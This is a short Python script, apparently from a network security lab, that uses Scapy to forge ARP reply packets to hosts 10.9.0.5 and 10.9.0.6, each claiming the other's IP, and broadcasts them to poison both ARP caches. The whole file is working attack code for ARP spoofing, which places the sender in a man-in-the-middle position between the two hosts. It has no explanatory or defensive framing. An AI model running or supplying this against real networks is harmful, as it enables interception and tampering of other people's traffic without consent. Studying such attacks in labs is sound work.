from scapy.all import *

# Tell A that B's IP is at M's MAC
pkt_to_A = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
    op=2,                     # 2 = ARP reply
    psrc="10.9.0.6",          # claim to be B
    pdst="10.9.0.5",          # send to A
    hwdst="ff:ff:ff:ff:ff:ff"
)

# Tell B that A's IP is at M's MAC
pkt_to_B = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
    op=2,
    psrc="10.9.0.5",          # claim to be A
    pdst="10.9.0.6",          # send to B
    hwdst="ff:ff:ff:ff:ff:ff"
)

sendp(pkt_to_A, iface="eth0")
sendp(pkt_to_B, iface="eth0")
print("Poisoned both caches.")
